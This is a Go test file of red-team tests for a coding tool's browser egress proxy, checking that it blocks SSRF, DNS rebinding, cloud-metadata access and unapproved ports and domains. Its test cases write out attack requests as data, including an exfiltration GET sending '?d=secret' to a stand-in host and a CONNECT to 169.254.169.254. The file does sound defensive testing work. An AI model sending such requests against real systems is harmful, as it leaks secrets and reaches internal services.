package browser_test

import (
	"bufio"
	"context"
	"errors"
	"io"
	"net"
	"net/http"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/OplaTech-Studio/kode/internal/tools"
	"github.com/OplaTech-Studio/kode/internal/ui"
)

// startProxiedBrowser opens approved.example so Chrome is launched, then
// returns the egress proxy address taken from Chrome's argv.
func startProxiedBrowser(t *testing.T, h *browserHarness) string {
	t.Helper()
	out, err := h.reg.Execute(context.Background(), "browser_open", mustRawJSON(t, map[string]any{"url": "https://approved.example/"}))
	if err != nil || out.IsError {
		t.Fatalf("browser_open: err=%v out=%+v", err, out)
	}
	h.mu.Lock()
	defer h.mu.Unlock()
	var proxyAddr string
	var bypassLoopback bool
	for _, a := range h.launchedSpecs[len(h.launchedSpecs)-1].Args {
		if v, ok := strings.CutPrefix(a, "--proxy-server=http://"); ok {
			proxyAddr = v
		}
		bypassLoopback = bypassLoopback || a == "--proxy-bypass-list=<-loopback>"
	}
	host, _, err := net.SplitHostPort(proxyAddr)
	if err != nil || host != "127.0.0.1" {
		t.Fatalf("Chrome must be pointed at a loopback egress proxy, got %q", proxyAddr)
	}
	if !bypassLoopback {
		t.Fatal("Chrome must send loopback traffic through the proxy too (<-loopback)")
	}
	return proxyAddr
}

func proxyRoundTrip(t *testing.T, proxyAddr, rawRequest string) (int, net.Conn, *bufio.Reader) {
	t.Helper()
	c := dialProxy(t, proxyAddr)
	t.Cleanup(func() { _ = c.Close() })
	_ = c.SetDeadline(time.Now().Add(5 * time.Second))
	if _, err := io.WriteString(c, rawRequest); err != nil {
		t.Fatalf("write proxy request: %v", err)
	}
	br := bufio.NewReader(c)
	// A 2xx answer to CONNECT has no body: the tunnel starts right after it.
	method, _, _ := strings.Cut(rawRequest, " ")
	resp, err := http.ReadResponse(br, &http.Request{Method: method})
	if errors.Is(err, io.ErrUnexpectedEOF) { // hung up, as where no server is
		return 0, c, br
	}
	if err != nil {
		t.Fatalf("read proxy response: %v", err)
	}
	_ = resp.Body.Close()
	return resp.StatusCode, c, br
}

func dialProxy(t *testing.T, proxyAddr string) net.Conn {
	t.Helper()
	d := net.Dialer{Timeout: 2 * time.Second}
	c, err := d.DialContext(context.Background(), "tcp", proxyAddr)
	if err != nil {
		t.Fatalf("dial proxy: %v", err)
	}
	return c
}

func connectReq(target string) string {
	return "CONNECT " + target + " HTTP/1.1\r\nHost: " + target + "\r\n\r\n"
}

func (h *browserHarness) dialedSnapshot() []string {
	h.mu.Lock()
	defer h.mu.Unlock()
	return slices.Clone(h.dialed)
}

// The page at work runs on this machine. One answer opens its port, and no page
// gets to another or has the user asked for it.
func TestRedTeamBrowserReachesOnlyTheLocalPortThatWasOpened(t *testing.T) {
	t.Parallel()
	approver := &testWebApprover{canAnswer: true, decide: func(req ui.WebPrompt) ui.ApprovalResult {
		return ui.ApprovalResult{Approved: strings.Contains(req.URL, ":8080")}
	}}
	h := newBrowserHarness(t, []string{"approved.example", "looprebind.approved.example"}, nil, false, approver)
	open := func(url string) tools.CallOutput {
		t.Helper()
		out, err := h.reg.Execute(context.Background(), "browser_open", mustRawJSON(t, map[string]any{"url": url}))
		if err != nil {
			t.Fatal(err)
		}
		return out
	}
	asked := func(want int) {
		t.Helper()
		approver.mu.Lock()
		defer approver.mu.Unlock()
		if len(approver.prompts) != want {
			t.Fatalf("the user was asked %d times, want %d: %+v", len(approver.prompts), want, approver.prompts)
		}
	}

	h.cdp.mu.Lock()
	h.cdp.openFetchChain = []fakeFetchStep{{URL: "http://127.0.0.1:8080/api", ResourceType: "XHR"}, {URL: "http://localhost:6379/", ResourceType: "XHR"}}
	h.cdp.mu.Unlock()
	proxyAddr := startProxiedBrowser(t, h)
	h.cdp.mu.Lock()
	refused := len(h.cdp.failedRequests)
	h.cdp.mu.Unlock()
	if refused != 2 {
		t.Fatalf("a public page had %d of its 2 requests to this machine refused", refused)
	}
	asked(0)

	if out := open("http://127.0.0.1:8080/"); out.IsError {
		t.Fatalf("the page at work: %+v", out)
	}
	h.cdp.mu.Lock()
	refused = len(h.cdp.failedRequests) - refused
	h.cdp.mu.Unlock()
	if refused != 1 {
		t.Errorf("%d requests of the page at work were refused, want that for another port", refused)
	}
	asked(1)
	open("http://localhost:8080/next")
	asked(1)
	if out := open("http://127.0.0.1:9090/"); !out.IsError {
		t.Error("another port was opened although the user said no")
	}
	asked(2)

	for target, want := range map[string]bool{
		"127.0.0.1:8080": true, "localhost:8080": true, "127.0.0.1:6379": false, "127.0.0.1:9090": false,
		"looprebind.approved.example:8080": false,
	} {
		before := len(h.dialedSnapshot())
		code, _, _ := proxyRoundTrip(t, proxyAddr, connectReq(target))
		if got := code == http.StatusOK && len(h.dialedSnapshot()) > before; got != want {
			t.Errorf("%s reached = %v, want %v", target, got, want)
		}
	}
}

func TestRedTeamBrowserEgressProxyEnforcesSSRFRebindingAndDomainPolicy(t *testing.T) {
	t.Parallel()

	allow := []string{
		"approved.example", "private.approved.example", "imds.approved.example",
		"mapped6.approved.example", "ula6.approved.example", "mixed.approved.example",
		"rebind.approved.example", "localhost", "127.0.0.1",
	}
	h := newBrowserHarness(t, allow, []string{"denied.example"}, false, nil)
	proxyAddr := startProxiedBrowser(t, h)

	// An allowed public host is tunnelled to the address kode checked, as an
	// IP literal: the socket never depends on a second DNS answer.
	code, c, br := proxyRoundTrip(t, proxyAddr, connectReq("approved.example:443"))
	if code != http.StatusOK {
		t.Fatalf("CONNECT approved.example = %d, want 200", code)
	}
	if _, err := io.WriteString(c, "ping"); err != nil {
		t.Fatal(err)
	}
	echoed := make([]byte, 4)
	if _, err := io.ReadFull(br, echoed); err != nil || string(echoed) != "ping" {
		t.Fatalf("tunnel did not relay bytes: %q err=%v", echoed, err)
	}
	if got := h.dialedSnapshot(); !slices.Equal(got, []string{"93.184.216.34:443"}) {
		t.Fatalf("proxy dialed %v, want the checked IP 93.184.216.34:443", got)
	}

	refused := []struct{ name, req string }{
		{"RFC1918 via DNS", connectReq("private.approved.example:443")},
		{"cloud metadata via DNS", connectReq("imds.approved.example:80")},
		{"IPv4-mapped IPv6 metadata", connectReq("mapped6.approved.example:443")},
		{"IPv6 ULA", connectReq("ula6.approved.example:443")},
		{"one private record among public ones", connectReq("mixed.approved.example:443")},
		{"metadata IP literal", connectReq("169.254.169.254:80")},
		{"loopback literal without allow_private", connectReq("127.0.0.1:22")},
		{"localhost without allow_private", connectReq("localhost:6379")},
		{"denied domain", connectReq("denied.example:443")},
		{"unapproved domain (WebSocket or worker exfiltration)", connectReq("exfil.unapproved.example:443")},
		{"plain http to a public host", "GET http://approved.example/ HTTP/1.1\r\nHost: approved.example\r\n\r\n"},
		{"plain http to unapproved host", "GET http://exfil.unapproved.example/?d=secret HTTP/1.1\r\nHost: exfil.unapproved.example\r\n\r\n"},
		{"garbage request", "NOT-HTTP\r\n\r\n"},
	}
	for _, tc := range refused {
		t.Run(tc.name, func(t *testing.T) {
			before := len(h.dialedSnapshot())
			code, _, _ := proxyRoundTrip(t, proxyAddr, tc.req)
			if code == http.StatusOK {
				t.Fatalf("proxy allowed %s", tc.name)
			}
			if after := h.dialedSnapshot(); len(after) != before {
				t.Fatalf("proxy opened a socket for %s: %v", tc.name, after[before:])
			}
		})
	}

	// DNS rebinding: the first answer is public, the next one private. Each
	// connection resolves once and dials what it checked, so the second
	// connection is refused instead of reaching 192.168.1.1.
	if code, _, _ := proxyRoundTrip(t, proxyAddr, connectReq("rebind.approved.example:443")); code != http.StatusOK {
		t.Fatalf("first rebind CONNECT = %d, want 200", code)
	}
	if code, _, _ := proxyRoundTrip(t, proxyAddr, connectReq("rebind.approved.example:443")); code == http.StatusOK {
		t.Fatal("rebinding to 192.168.1.1 was tunnelled")
	}
	for _, d := range h.dialedSnapshot() {
		if !strings.HasPrefix(d, "93.184.216.34:") {
			t.Fatalf("proxy dialed a non-public or unresolved address %q", d)
		}
	}

	con, err := h.reg.Execute(context.Background(), "browser_console", mustRawJSON(t, map[string]any{}))
	if err != nil || !strings.Contains(con.Content, "[network blocked] exfil.unapproved.example") {
		t.Fatalf("blocked egress must be visible in browser_console: err=%v\n%s", err, con.Content)
	}

	// The proxy dies with the browser: nothing relays through it after close.
	// A parallel test may already listen on the freed port, so a connection
	// alone proves nothing; an approved CONNECT this proxy would dial does.
	if err := h.mgr.Close(); err != nil {
		t.Fatal(err)
	}
	dialedBefore := len(h.dialedSnapshot())
	d := net.Dialer{Timeout: time.Second}
	if c, err := d.DialContext(context.Background(), "tcp", proxyAddr); err == nil {
		_, _ = io.WriteString(c, connectReq("approved.example:443"))
		_ = c.SetReadDeadline(time.Now().Add(time.Second))
		_, _ = c.Read(make([]byte, 64))
		_ = c.Close()
	}
	if got := h.dialedSnapshot(); len(got) != dialedBefore {
		t.Fatalf("egress proxy still relays after Manager.Close: dialed %v", got[dialedBefore:])
	}
}

func TestRedTeamBrowserEgressProxyAdmitsSessionApprovalsOnlyAndBoundsConnections(t *testing.T) {
	t.Parallel()

	approver := &testWebApprover{
		canAnswer: true,
		decide: func(req ui.WebPrompt) ui.ApprovalResult {
			return ui.ApprovalResult{Approved: req.Domain == "approved.example", Choice: ui.ChoiceYes}
		},
	}
	h := newBrowserHarness(t, nil, nil, false, approver)
	proxyAddr := startProxiedBrowser(t, h)

	// A one-time approval covers the page's own connections (WebSocket,
	// workers) for this browser session without a second prompt.
	if code, _, _ := proxyRoundTrip(t, proxyAddr, connectReq("approved.example:443")); code != http.StatusOK {
		t.Fatalf("CONNECT to the approved page domain = %d, want 200", code)
	}
	if code, _, _ := proxyRoundTrip(t, proxyAddr, connectReq("cdn.approved.example:443")); code == http.StatusOK {
		t.Fatal("a domain never approved was tunnelled")
	}
	approver.mu.Lock()
	prompts := len(approver.prompts)
	approver.mu.Unlock()
	if prompts != 1 {
		t.Fatalf("got %d approval prompts, want exactly 1 (no prompt per subresource, none from the proxy)", prompts)
	}

	// Idle connections beyond the cap are closed at once instead of piling up.
	var held []net.Conn
	t.Cleanup(func() {
		for _, c := range held {
			_ = c.Close()
		}
	})
	for range 64 {
		held = append(held, dialProxy(t, proxyAddr))
	}
	time.Sleep(100 * time.Millisecond)
	extra := dialProxy(t, proxyAddr)
	defer func() { _ = extra.Close() }()
	_ = extra.SetReadDeadline(time.Now().Add(3 * time.Second))
	if _, err := extra.Read(make([]byte, 1)); !errors.Is(err, io.EOF) {
		t.Fatalf("connection over the cap should be closed immediately, read err = %v", err)
	}

	// browser_close forgets one-time approvals.
	if out, err := h.reg.Execute(context.Background(), "browser_close", mustRawJSON(t, map[string]any{})); err != nil || out.IsError {
		t.Fatalf("browser_close: err=%v out=%+v", err, out)
	}
	startProxiedBrowser(t, h)
	approver.mu.Lock()
	prompts = len(approver.prompts)
	approver.mu.Unlock()
	if prompts != 2 {
		t.Fatalf("reopening after browser_close should ask again, got %d prompts", prompts)
	}
}
